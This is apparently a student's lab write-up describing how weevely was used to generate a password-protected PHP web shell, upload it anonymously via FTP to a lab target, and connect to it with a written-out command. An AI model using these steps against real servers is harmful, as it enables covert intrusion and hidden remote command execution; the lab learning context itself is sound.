In this lab we used a tool called weevely to create a reverse shell that was encrypted. We used this in two ways specifically using a vulnerable target from the last lab.

First, we use weevely to create a web shell. 

`weevely generate [create a password] [local path to save to]`

This creates a shell that's password locked so packet capturing software such as wireshark is rendered ineffective. From this I used ftp to upload the shell anonymously, and triggered it with the following:

`weevely http://10.0.5.25/upload/waycheisback.php wassup`

The output of this is being able to use the web shell in our terminal, rather than a browser, and what I execute is masqueraded.

On reflection, I do want to know what other more active encryption methods threat actors use. They're rather petty, so I doubt it'd be too hard to find a more complex program akin to this one.
